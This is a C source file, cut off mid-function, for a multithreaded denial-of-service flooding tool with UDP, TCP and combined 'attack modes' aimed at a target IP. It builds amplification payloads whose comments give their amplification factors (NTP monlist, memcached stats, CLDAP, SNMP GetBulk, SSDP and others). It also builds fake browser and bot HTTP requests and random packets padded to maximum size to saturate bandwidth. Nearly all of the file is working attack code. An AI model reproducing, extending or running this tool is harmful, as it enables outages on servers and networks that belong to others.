#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <netinet/in.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/uio.h>
#include <signal.h>
#include <sys/epoll.h>
#include <sys/resource.h>

/* ==================== TUNABLE CONSTANTS ==================== */
#define MAX_PACKET_SIZE     1472
#define MAX_THREADS         1024
#define MAX_BURST           8192
#define MAX_PAYLOADS        10000
#define SOCKETS_PER_THREAD  16
#define TIME_CHECK_INTERVAL 4096   /* check time less frequently */
#define SNDBUF_SIZE         (128 * 1024 * 1024)   /* 128MB send buffer */
#define GSO_SEGMENT_SIZE    1472
#define GSO_BATCH_SIZE      65507                  /* max UDP payload */
#define UDP_SEGMENT          103                   /* if not defined */

/* Fast time check using rdtsc (x86) — avoids syscall overhead */
static inline uint64_t rdtsc_now(void) {
    uint32_t lo, hi;
    __asm__ volatile ("rdtsc" : "=a"(lo), "=d"(hi));
    return ((uint64_t)hi << 32) | lo;
}

/* Pre-computed: rdtsc ticks per nanosecond (calibrated once at startup) */
static double tsc_per_ns = 0.0;

static void calibrate_tsc(void) {
    struct timespec t1, t2;
    clock_gettime(CLOCK_MONOTONIC, &t1);
    uint64_t start = rdtsc_now();
    /* Busy-wait ~10ms for calibration */
    struct timespec req = {0, 10000000};
    nanosleep(&req, NULL);
    clock_gettime(CLOCK_MONOTONIC, &t2);
    uint64_t end = rdtsc_now();
    double ns_elapsed = (t2.tv_sec - t1.tv_sec) * 1e9 + (t2.tv_nsec - t1.tv_nsec);
    tsc_per_ns = (double)(end - start) / ns_elapsed;
}

static inline uint64_t fast_monotonic_ns(void) {
    if (__builtin_expect(tsc_per_ns > 0.0, 1))
        return (uint64_t)((double)rdtsc_now() / tsc_per_ns);
    /* Fallback */
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}


/* Attack modes */
#define MODE_UDP   0
#define MODE_TCP   1
#define MODE_BOTH  2

typedef struct {
    char ip_target[64];
    int port;
    int duration;
    int packet_size;
    int threads;
    int burst_size;
    int num_processes;
    int use_gso;        /* UDP Generic Segmentation Offload */
    int attack_mode;    /* MODE_UDP, MODE_TCP, MODE_BOTH */
} config_t;

typedef struct {
    config_t *cfg;
    int thread_id;
    int process_id;
    int use_tcp;        /* 0=UDP thread, 1=TCP thread */
} thread_arg_t;

/* ==================== PAYLOAD STORAGE ==================== */
static char payloads[MAX_PAYLOADS][MAX_PACKET_SIZE] __attribute__((aligned(64)));
static int payload_lens[MAX_PAYLOADS] __attribute__((aligned(64)));
static volatile int total_payloads = 0;

/* Pre-shuffled index table per-thread to eliminate RNG from hot loop */
static __thread int shuffle_table[MAX_PAYLOADS] __attribute__((aligned(64)));
static __thread int shuffle_pos = 0;

/* ==================== FAST PRNG (xorshift128+) ==================== */
static __thread uint64_t s0, s1 __attribute__((aligned(16)));

static inline void seed_rng(int id) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    s0 = (uint64_t)ts.tv_nsec ^ ((uint64_t)id << 32) ^ (uint64_t)getpid() ^ 0xBEEFCAFE12345678ULL;
    s1 = s0 * 6364136223846793005ULL + 1442695040888963407ULL;
    if (s0 == 0) s0 = 0xdeadbeefcafe1234ULL;
    if (s1 == 0) s1 = 0x1234567890abcdefULL;
}

static inline uint64_t fast_rand(void) {
    uint64_t x = s0;
    uint64_t y = s1;
    s0 = y;
    x ^= x << 23;
    s1 = x ^ y ^ (x >> 17) ^ (y >> 26);
    return s1 + y;
}

/* Fast range reduction (Lemire) — avoids expensive % operator */
static inline uint32_t fast_range(uint32_t x, uint32_t s) {
    uint64_t m = (uint64_t)x * (uint64_t)s;
    return (uint32_t)(m >> 32);
}

/* Fisher-Yates shuffle for pre-shuffled payload indices */
static void build_shuffle_table(void) {
    for (int i = 0; i < total_payloads; i++)
        shuffle_table[i] = i;
    for (int i = total_payloads - 1; i > 0; i--) {
        uint32_t j = fast_range((uint32_t)fast_rand(), (uint32_t)(i + 1));
        int tmp = shuffle_table[i];
        shuffle_table[i] = shuffle_table[j];
        shuffle_table[j] = tmp;
    }
    shuffle_pos = 0;
}

static inline int next_payload_idx(void) {
    if (__builtin_expect(shuffle_pos >= total_payloads, 0)) {
        build_shuffle_table();
    }
    return shuffle_table[shuffle_pos++];
}

/* ==================== PROTOCOL HEADER TEMPLATES ==================== */

/* Realistic DNS query builder — random txn ID, multiple record types */
static int build_dns_query(char *buf, int bufsz, const char *domain) {
    if (bufsz < 12 + (int)strlen(domain) + 4 + 4) return 0;
    int off = 0;
    /* DNS Header */
    uint16_t txn_id = (uint16_t)(fast_rand() & 0xFFFF);
    buf[off++] = txn_id >> 8;   buf[off++] = txn_id & 0xFF;
    buf[off++] = 0x01; buf[off++] = 0x00; /* Flags: standard query, recursion desired */
    buf[off++] = 0x00; buf[off++] = 0x01; /* Questions: 1 */
    buf[off++] = 0x00; buf[off++] = 0x00; /* Answer RRs: 0 */
    buf[off++] = 0x00; buf[off++] = 0x00; /* Authority RRs: 0 */
    buf[off++] = 0x00; buf[off++] = 0x00; /* Additional RRs: 0 */
    /* QNAME: encode domain */
    const char *p = domain;
    while (*p) {
        const char *dot = strchr(p, '.');
        int len = dot ? (int)(dot - p) : (int)strlen(p);
        if (off + 1 + len + 4 >= bufsz) return off;
        buf[off++] = (char)len;
        memcpy(buf + off, p, len);
        off += len;
        p += len;
        if (*p == '.') p++;
    }
    buf[off++] = 0x00; /* Root label */
    /* QTYPE: random from A/AAAA/MX/TXT/SRV */
    static const uint16_t qtypes[] = {1, 28, 15, 16, 33, 255};
    uint16_t qtype = qtypes[fast_rand() % 6];
    buf[off++] = qtype >> 8;   buf[off++] = qtype & 0xFF;
    buf[off++] = 0x00;         buf[off++] = 0x01; /* QCLASS: IN */
    return off;
}

/* Realistic NTP v4 request with proper root delay/dispersion */
static int build_ntp_request(char *buf, int bufsz) {
    if (bufsz < 48) return 0;
    memset(buf, 0, 48);
    buf[0] = 0x23; /* LI=0, Version=4, Mode=3 (client) */
    buf[1] = 0x00; /* Stratum: unspecified */
    buf[2] = 0x06; /* Poll: 64s */
    buf[3] = 0xEC; /* Precision: -20 */
    /* Root delay: 0x00001000 (~1/256s) */
    buf[4] = 0x00; buf[5] = 0x00; buf[6] = 0x10; buf[7] = 0x00;
    /* Root dispersion: 0x00001000 */
    buf[8] = 0x00; buf[9] = 0x00; buf[10] = 0x10; buf[11] = 0x00;
    /* Reference ID: "GPS" */
    buf[12] = 'G'; buf[13] = 'P'; buf[14] = 'S'; buf[15] = 0x00;
    /* Reference timestamp: current time in NTP epoch (seconds since 1900) */
    uint64_t now = (uint64_t)time(NULL) + 2208988800ULL;
    uint64_t ntp_sec = now << 32;
    memcpy(buf + 16, &ntp_sec, 8);
    /* Origin timestamp: random */
    uint64_t orig = fast_rand();
    memcpy(buf + 24, &orig, 8);
    /* Receive timestamp: zero */
    /* Transmit timestamp: current time */
    memcpy(buf + 40, &ntp_sec, 8);
    return 48;
}

/* Realistic SNMP v2c GetBulk request */
static int build_snmp_getbulk(char *buf, int bufsz, const char *community) {
    if (bufsz < 64) return 0;
    int clen = (int)strlen(community);
    int off = 0;
    /* We'll build a minimal valid SNMP message */
    /* Total message length placeholder at buf[1] */
    buf[off++] = 0x30; /* SEQUENCE */
    int lenpos = off++;
    /* Version */
    buf[off++] = 0x02; buf[off++] = 0x01; buf[off++] = 0x01; /* v2c */
    /* Community string */
    buf[off++] = 0x04; buf[off++] = (char)clen;
    memcpy(buf + off, community, clen); off += clen;
    /* GetBulkRequest PDU (0xA5) */
    buf[off++] = 0xA5;
    int pdupos = off++;
    /* Request ID */
    buf[off++] = 0x02; buf[off++] = 0x04;
    uint32_t reqid = (uint32_t)fast_rand();
    buf[off++] = reqid >> 24; buf[off++] = (reqid >> 16) & 0xFF;
    buf[off++] = (reqid >> 8) & 0xFF; buf[off++] = reqid & 0xFF;
    /* Non-repeaters: 0 */
    buf[off++] = 0x02; buf[off++] = 0x01; buf[off++] = 0x00;
    /* Max-repetitions: 50 (amplification) */
    buf[off++] = 0x02; buf[off++] = 0x01; buf[off++] = 0x32;
    /* Variable bindings list */
    buf[off++] = 0x30; buf[off++] = 0x0D;
    /* OID: 1.3.6.1.2.1.1 (system subtree) */
    buf[off++] = 0x06; buf[off++] = 0x08;
    buf[off++] = 0x2b; buf[off++] = 0x06; buf[off++] = 0x01;
    buf[off++] = 0x02; buf[off++] = 0x01; buf[off++] = 0x01;
    buf[off++] = 0x01; buf[off++] = 0x00;
    /* Fix lengths */
    buf[pdupos] = (char)(off - pdupos - 1);
    buf[lenpos] = (char)(off - lenpos - 1);
    return off;
}

/* Realistic SSDP M-SEARCH with proper headers */
static int build_ssdp_search(char *buf, int bufsz) {
    static const char *stypes[] = {
        "ssdp:all", "upnp:rootdevice", "urn:schemas-upnp-org:device:MediaServer:1",
        "urn:schemas-upnp-org:service:ContentDirectory:1", "urn:microsoft.com:service:X_MS_MediaReceiverRegistrar:1"
    };
    const char *st = stypes[fast_rand() % 5];
    int mx = 1 + (int)(fast_rand() % 4);
    return snprintf(buf, bufsz,
        "M-SEARCH * HTTP/1.1\r\n"
        "HOST: 239.255.255.250:1900\r\n"
        "MAN: \"ssdp:discover\"\r\n"
        "ST: %s\r\n"
        "MX: %d\r\n"
        "USER-AGENT: UPnP/1.1 MiniUPnPd/2.2.3\r\n"
        "\r\n", st, mx);
}

/* Realistic CoAP request */
static int build_coap_request(char *buf, int bufsz) {
    if (bufsz < 20) return 0;
    int off = 0;
    /* Ver=1, Type=NON(1), TKL=0 */
    buf[off++] = 0x50;
    /* Code: GET (0.01) */
    buf[off++] = 0x01;
    /* Message ID: random */
    uint16_t mid = (uint16_t)fast_rand();
    buf[off++] = mid >> 8; buf[off++] = mid & 0xFF;
    /* Uri-Path: "well-known/core" */
    buf[off++] = 0xbb; /* Option 11 (Uri-Path), delta=11 */
    buf[off++] = 0x05; /* length=5 */
    memcpy(buf + off, "core\x05", 5); off += 5; /* wait, let me fix this */
    /* Actually: Uri-Path "core" */
    buf[off - 2] = 0x04; /* length=4 */
    memcpy(buf + off - 5, "core", 4);
    off = off - 5 + 4;
    /* Uri-Path: ".well-known" */
    buf[off++] = 0x0b; /* length=11 */
    memcpy(buf + off, ".well-known", 11); off += 11;
    return off;
}

/* ==================== PAYLOAD GENERATION ==================== */
static void add_payload(const unsigned char *data, int len) {
    if (total_payloads >= MAX_PAYLOADS || len > MAX_PACKET_SIZE || len <= 0) return;
    memcpy(payloads[total_payloads], data, len);
    payload_lens[total_payloads] = len;
    total_payloads++;
}

static void generate_payloads(void) {
    char tmpbuf[1500];
    int len;

    /* --- DNS Queries (multiple realistic domains × multiple record types) --- */
    static const char *dns_domains[] = {
        "www.google.com", "www.facebook.com", "www.amazon.com",
        "www.microsoft.com", "www.apple.com", "www.cloudflare.com",
        "www.github.com", "www.youtube.com", "www.twitter.com",
        "www.reddit.com", "www.netflix.com", "www.spotify.com",
        "api.stripe.com", "cdn.jsdelivr.net", "fonts.googleapis.com"
    };
    for (int i = 0; i < 15; i++) {
        len = build_dns_query(tmpbuf, sizeof(tmpbuf), dns_domains[i]);
        if (len > 0) add_payload((unsigned char *)tmpbuf, len);
    }

    /* --- NTP v4 proper requests (multiple variants) --- */
    for (int i = 0; i < 5; i++) {
        len = build_ntp_request(tmpbuf, sizeof(tmpbuf));
        if (len > 0) add_payload((unsigned char *)tmpbuf, len);
    }

    /* --- NTP Monlist (amplification ~557x) — legacy but still works --- */
    const unsigned char ntp_monlist[] = "\x17\x00\x03\x2a\x00\x00\x00\x00";
    add_payload(ntp_monlist, sizeof(ntp_monlist));

    /* --- SNMP v2c GetBulk (multiple community strings) --- */
    static const char *snmp_communities[] = {"public", "private", "community", "manager"};
    for (int i = 0; i < 4; i++) {
        len = build_snmp_getbulk(tmpbuf, sizeof(tmpbuf), snmp_communities[i]);
        if (len > 0) add_payload((unsigned char *)tmpbuf, len);
    }

    /* --- SSDP M-SEARCH (multiple ST types) --- */
    for (int i = 0; i < 5; i++) {
        len = build_ssdp_search(tmpbuf, sizeof(tmpbuf));
        if (len > 0) add_payload((unsigned char *)tmpbuf, len);
    }

    /* --- CLDAP (amplification ~56x) --- */
    const unsigned char cldap[] = "\x30\x84\x00\x00\x00\x29\x02\x01\x01\x63\x84\x00\x00\x00\x22\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00\xa0\x84\x00\x00\x00\x0c\x30\x84\x00\x00\x00\x08\x04\x00\x04\x00\x04\x00\x04\x00";
    add_payload(cldap, sizeof(cldap) - 1);

    /* --- mDNS (amplification ~5x) --- */
    const unsigned char mDNS[] = "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x09_services\x07_dns-sd\x04_udp\x05local\x00\x00\x0C\x00\x01";
    add_payload(mDNS, sizeof(mDNS) - 1);

    /* --- Memcached stats (amplification ~51000x) --- */
    const unsigned char memcached_stats[] = "\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n";
    add_payload(memcached_stats, sizeof(memcached_stats) - 1);
    /* Memcached version request */
    const unsigned char memcached_ver[] = "\x00\x00\x00\x00\x00\x01\x00\x00version\r\n";
    add_payload(memcached_ver, sizeof(memcached_ver) - 1);

    /* --- CoAP requests (multiple paths) --- */
    const unsigned char coap[] = "\x40\x01\x00\x01\xbb\x2e\x77\x65\x6c\x6c\x2d\x6b\x6e\x6f\x77\x6e\x04\x63\x6f\x72\x65";
    add_payload(coap, sizeof(coap) - 1);
    /* CoAP GET / */
    const unsigned char coap_root[] = "\x40\x01\x00\x02";
    add_payload(coap_root, sizeof(coap_root) - 1);

    /* --- STUN Binding Request (with random transaction ID) --- */
    for (int i = 0; i < 3; i++) {
        unsigned char stun[20];
        stun[0] = 0x00; stun[1] = 0x01; /* Binding Request */
        stun[2] = 0x00; stun[3] = 0x00; /* Length: 0 */
        stun[4] = 0x21; stun[5] = 0x12; stun[6] = 0xa4; stun[7] = 0x42; /* Magic cookie */
        /* Random transaction ID */
        for (int j = 8; j < 20; j++) stun[j] = (unsigned char)(fast_rand() & 0xFF);
        add_payload(stun, 20);
    }

    /* --- Minecraft Server List Ping --- */
    const unsigned char mc_ping[] = "\xFE\x01";
    add_payload(mc_ping, sizeof(mc_ping) - 1);
    /* Minecraft handshake + status request */
    const unsigned char mc_status[] = "\x00\x04\x09\x6c\x6f\x63\x61\x6c\x68\x6f\x73\x74\x63\xdd\x01";
    add_payload(mc_status, sizeof(mc_status) - 1);

    /* --- Valve Source Engine Query --- */
    const unsigned char valve_ping[] = "\xFF\xFF\xFF\xFFTSource Engine Query";
    add_payload(valve_ping, sizeof(valve_ping) - 1);
    /* Valve A2S_INFO challenge */
    const unsigned char valve_challenge[] = "\xFF\xFF\xFF\xFF\x55\x00\x00\x00\x00";
    add_payload(valve_challenge, sizeof(valve_challenge) - 1);

    /* --- Quake3 getstatus --- */
    const unsigned char q3status[] = "\xFF\xFF\xFF\xFFgetstatus";
    add_payload(q3status, sizeof(q3status) - 1);
    /* Quake3 getinfo */
    const unsigned char q3info[] = "\xFF\xFF\xFF\xFFgetinfo";
    add_payload(q3info, sizeof(q3info) - 1);

    /* --- OpenVPN P_CONTROL_HARD_RESET_CLIENT_V2 --- */
    const unsigned char openvpn[] = "\x38\x01\x00\x00\x00\x00\x00\x00\x00";
    add_payload(openvpn, sizeof(openvpn) - 1);
    /* OpenVPN with session ID */
    unsigned char openvpn_sess[14];
    memset(openvpn_sess, 0, sizeof(openvpn_sess));
    openvpn_sess[0] = 0x38; openvpn_sess[1] = 0x01;
    for (int j = 2; j < 10; j++) openvpn_sess[j] = (unsigned char)(fast_rand() & 0xFF);
    add_payload(openvpn_sess, sizeof(openvpn_sess));

    /* --- Wireguard Initiation (Type 1) --- */
    unsigned char wg[148];
    memset(wg, 0, sizeof(wg));
    wg[0] = 0x01; /* Type: Initiation */
    wg[1] = 0x00; wg[2] = 0x00; wg[3] = 0x00;
    /* Random sender index */
    wg[4] = (unsigned char)(fast_rand() & 0xFF);
    wg[5] = (unsigned char)((fast_rand() >> 8) & 0xFF);
    add_payload(wg, sizeof(wg));

    /* --- QUIC Initial (Version Negotiation trigger) --- */
    unsigned char quic_init[1200];
    memset(quic_init, 0, sizeof(quic_init));
    quic_init[0] = 0xc0; /* Long header, Initial */
    quic_init[1] = 0x00; quic_init[2] = 0x00; quic_init[3] = 0x00; quic_init[4] = 0x01;
    quic_init[5] = 0x08; /* DCID len */
    /* Random DCID */
    for (int j = 6; j < 14; j++) quic_init[j] = (unsigned char)(fast_rand() & 0xFF);
    add_payload(quic_init, 1200);

    /* --- SIP OPTIONS (multiple variants) --- */
    static const char *sip_targets[] = {"target", "sip.example.com", "pbx.local"};
    for (int i = 0; i < 3; i++) {
        len = snprintf(tmpbuf, sizeof(tmpbuf),
            "OPTIONS sip:test@%s SIP/2.0\r\n"
            "Via: SIP/2.0/UDP 192.168.1.%d:5060;branch=z9hG4bK-%08x\r\n"
            "From: <sip:scanner@192.168.1.%d>;tag=%08x\r\n"
            "To: <sip:test@%s>\r\n"
            "Call-ID: %08x%08x@192.168.1.%d\r\n"
            "CSeq: 1 OPTIONS\r\n"
            "Contact: <sip:scanner@192.168.1.%d:5060>\r\n"
            "Max-Forwards: 70\r\n"
            "User-Agent: Asterisk PBX 18.16.0\r\n"
            "Accept: application/sdp\r\n"
            "Content-Length: 0\r\n\r\n",
            sip_targets[i], 1 + (i % 254), (uint32_t)fast_rand(),
            1 + (i % 254), (uint32_t)fast_rand(),
            sip_targets[i], (uint32_t)fast_rand(), (uint32_t)fast_rand(),
            1 + (i % 254), 1 + (i % 254));
        add_payload((unsigned char *)tmpbuf, len);
    }

    /* --- Teamspeak 3 serverinfo --- */
    const unsigned char ts3[] = "\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x02";
    add_payload(ts3, sizeof(ts3) - 1);
    /* TS3 serverquery */
    const unsigned char ts3_query[] = "\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x04";
    add_payload(ts3_query, sizeof(ts3_query) - 1);

    /* --- ARD Apple Remote Desktop --- */
    const unsigned char ard[] = "\x00\x14\x00\x01\x03";
    add_payload(ard, sizeof(ard) - 1);

    /* --- Portmap/RPC --- */
    const unsigned char portmap[] = "\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\x00\x00\x00\x02\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(portmap, sizeof(portmap) - 1);

    /* --- Citrix --- */
    const unsigned char citrix[] = "\x1e\x00\x01\x30\x02\xfd\xa8\xe3\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(citrix, sizeof(citrix) - 1);

    /* --- RDP over UDP --- */
    const unsigned char rdp_udp[] = "\x00\x00\x00\x00\x00\x00\x00\xff\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(rdp_udp, sizeof(rdp_udp) - 1);

    /* --- DVR/CCTV Discovery --- */
    const unsigned char dvr[] = "\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(dvr, sizeof(dvr) - 1);

    /* --- Sentinel License Manager --- */
    const unsigned char sentinel[] = "\x7a\x00\x00\x00\x00\x00";
    add_payload(sentinel, sizeof(sentinel) - 1);

    /* --- TFTP Read Request --- */
    const unsigned char tftp[] = "\x00\x01\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64\x00\x6f\x63\x74\x65\x74\x00";
    add_payload(tftp, sizeof(tftp) - 1);

    /* --- Ubiquiti Discovery --- */
    const unsigned char ubnt[] = "\x01\x00\x00\x00";
    add_payload(ubnt, sizeof(ubnt) - 1);

    /* --- CharGEN --- */
    const unsigned char chargen[] = "\x00";
    add_payload(chargen, sizeof(chargen));

    /* --- DHCPDiscover with realistic fields --- */
    unsigned char dhcp[300];
    memset(dhcp, 0, sizeof(dhcp));
    dhcp[0] = 0x01; /* BOOTREQUEST */
    dhcp[1] = 0x01; /* Ethernet */
    dhcp[2] = 0x06; /* MAC length */
    dhcp[3] = 0x00; /* Hops */
    uint32_t xid = (uint32_t)fast_rand();
    dhcp[4] = xid >> 24; dhcp[5] = (xid >> 16) & 0xFF;
    dhcp[6] = (xid >> 8) & 0xFF; dhcp[7] = xid & 0xFF;
    /* Random MAC */
    for (int j = 28; j < 34; j++) dhcp[j] = (unsigned char)(fast_rand() & 0xFF);
    dhcp[236] = 0x63; dhcp[237] = 0x82; dhcp[238] = 0x53; dhcp[239] = 0x63; /* magic cookie */
    /* DHCP Options */
    int doff = 240;
    dhcp[doff++] = 0x35; dhcp[doff++] = 0x01; dhcp[doff++] = 0x01; /* DHCP Discover */
    dhcp[doff++] = 0x3d; dhcp[doff++] = 0x07; dhcp[doff++] = 0x01; /* Client ID */
    for (int j = 0; j < 6; j++) dhcp[doff++] = dhcp[28 + j]; /* MAC */
    dhcp[doff++] = 0x37; dhcp[doff++] = 0x04; /* Parameter request list */
    dhcp[doff++] = 0x01; dhcp[doff++] = 0x03; dhcp[doff++] = 0x06; dhcp[doff++] = 0x0f;
    dhcp[doff++] = 0xff; /* End */
    add_payload(dhcp, doff);

    /* --- IPMI RMCP GetChannelAuth --- */
    const unsigned char ipmi[] = "\x06\x00\xff\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x09\x20\x18\xc8\x81\x00\x38\x8e\x04\xb5";
    add_payload(ipmi, sizeof(ipmi) - 1);

    /* ===================== Max-size random junk payloads ===================== */
    srand(time(NULL) ^ getpid());
    int remaining = MAX_PAYLOADS - total_payloads;
    for (int i = 0; i < remaining; i++) {
        /* Bias towards larger packets for more bandwidth consumption */
        int len;
        int r = rand() % 100;
        if (r < 50)      len = MAX_PACKET_SIZE;             /* 50% max size */
        else if (r < 80)  len = 1000 + (rand() % 472);      /* 30% large */
        else               len = 200 + (rand() % 800);       /* 20% medium */
        for (int j = 0; j < len; j++) {
            payloads[total_payloads][j] = rand() % 256;
        }
        payload_lens[total_payloads] = len;
        total_payloads++;
    }
}

/* ==================== TCP PAYLOAD TEMPLATES ==================== */
static const char *tcp_http_payloads[] = {
    /* Chrome on Windows */
    "GET / HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nsec-ch-ua: \"Chromium\";v=\"124\", \"Google Chrome\";v=\"124\", \"Not-A.Brand\";v=\"99\"\r\nsec-ch-ua-mobile: ?0\r\nsec-ch-ua-platform: \"Windows\"\r\nUpgrade-Insecure-Requests: 1\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7\r\nAccept-Encoding: gzip, deflate, br, zstd\r\nAccept-Language: en-US,en;q=0.9\r\n\r\n",

    /* Firefox on macOS */
    "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:126.0) Gecko/20100101 Firefox/126.0\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate, br\r\nConnection: keep-alive\r\nUpgrade-Insecure-Requests: 1\r\nSec-Fetch-Dest: document\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Site: none\r\nSec-Fetch-User: ?1\r\n\r\n",

    /* Safari on iPhone */
    "GET / HTTP/1.1\r\nHost: %s\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nUser-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1\r\nAccept-Language: en-US,en;q=0.9\r\nAccept-Encoding: gzip, deflate, br\r\nConnection: keep-alive\r\n\r\n",

    /* curl */
    "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/8.4.0\r\nAccept: */*\r\n\r\n",

    /* wget */
    "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Wget/1.21.4\r\nAccept: */*\r\nAccept-Encoding: identity\r\nConnection: Keep-Alive\r\n\r\n",

    /* Bingbot */
    "GET /robots.txt HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)\r\nAccept: */*\r\nFrom: bingbot@microsoft.com\r\n\r\n",

    /* Googlebot */
    "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Linux; Android 6.0.1; Nexus 5X Build/MMB29P) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n\r\n",

    /* API request with auth header */
    "GET /api/v2/users/me HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: application/json, text/plain, */*\r\nAuthorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9\r\nX-Request-ID: %08x-%04x-%04x\r\nAccept-Encoding: gzip, deflate, br\r\nConnection: keep-alive\r\n\r\n",

    /* HTTP/1.1 POST with form data */
    "POST /login HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 47\r\nOrigin: https://%s\r\nReferer: https://%s/login\r\nAccept: text/html\r\nConnection: keep-alive\r\n\r\nusername=admin&password=%08x%08x%08x%08x",

    /* HEAD request (cache check) */
    "HEAD /assets/app.js HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nIf-Modified-Since: Wed, 15 May 2024 12:00:00 GMT\r\nIf-None-Match: \"%08x\"\r\nConnection: keep-alive\r\n\r\n",

    /* OPTIONS (CORS preflight) */
    "OPTIONS /api/data HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nOrigin: https://%s\r\nAccess-Control-Request-Method: POST\r\nAccess-Control-Request-Headers: content-type,authorization\r\n\r\n",

    /* HTTP/2 over TCP (h2c upgrade) */
    "GET / HTTP/1.1\r\nHost: %s\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAAQAAP__\r\nUser-Agent: Go-http-client/1.1\r\n\r\n",
};
#define NUM_HTTP_PAYLOADS (sizeof(tcp_http_payloads) / sizeof(tcp_http_payloads[0]))
#define NUM_HTTP_PAYLOADS (sizeof(tcp_http_payloads) / sizeof(tcp_http_payloads[0]))

/* Pre-built TCP payloads — large buffers to saturate bandwidth */
#define TCP_PAYLOAD_SLOTS  32
#define TCP_PAYLOAD_SIZE   65536   /* 64KB — must be multiple of 8 */
static char tcp_payloads[TCP_PAYLOAD_SLOTS][TCP_PAYLOAD_SIZE];
static int  tcp_payload_lens[TCP_PAYLOAD_SLOTS];
static int  tcp_total_payloads = 0;

static void generate_tcp_payloads(const char *target_ip) {
    tcp_total_payloads = 0;
    seed_rng(0xDEAD); /* Ensure PRNG is seeded for random values in headers */

    /* Build HTTP payloads with target IP and random values */
    for (int i = 0; i < (int)NUM_HTTP_PAYLOADS && tcp_total_payloads < TCP_PAYLOAD_SLOTS; i++) {
        /* Write HTTP header into start of buffer — use random hex values for realism */
        uint32_t r1 = (uint32_t)fast_rand(), r2 = (uint32_t)fast_rand();
        uint32_t r3 = (uint32_t)fast_rand(), r4 = (uint32_t)fast_rand();
        int hlen = snprintf(tcp_payloads[tcp_total_payloads], 1024,
                            tcp_http_payloads[i], target_ip, r1, r2 & 0xFFFF, r3 & 0xFFFF,
                            r1, r2, r3, r4);
        if (hlen < 0) hlen = 0;
        /* Pad to 64KB with random body data to maximize bytes sent */
        int body = TCP_PAYLOAD_SIZE - hlen;
        if (body > 0) {
            uint64_t v = (uint64_t)i * 0xdeadbeefcafeULL;
            char *p = tcp_payloads[tcp_total_payloads] + hlen;
            for (int j = 0; j < body; j += 8) {
                v ^= v << 13; v ^= v >> 7; v ^= v << 17;
                *(uint64_t *)(p + j) = v;
            }
        }
        tcp_payload_lens[tcp_total_payloads] = TCP_PAYLOAD_SIZE;
        tcp_total_payloads++;
    }

    /* Fill remaining slots with large random binary payloads */
    srand(time(NULL) ^ getpid() ^ 0xDEAD);
    while (tcp_total_payloads < TCP_PAYLOAD_SLOTS) {
        /* Always use full 64KB to maximise bandwidth pressure */
        uint64_t v = (uint64_t)tcp_total_payloads * 0xfeedface12345ULL ^ (uint64_t)getpid();
        for (int j = 0; j < TCP_PAYLOAD_SIZE; j += 8) {
            v ^= v << 13; v ^= v >> 7; v ^= v << 17;
            *(uint64_t *)(tcp_payloads[tcp_total_payloads] + j) = v;
        }
        tcp_payload_lens[tcp_total_payloads] = TCP_PAYLOAD_SIZE;
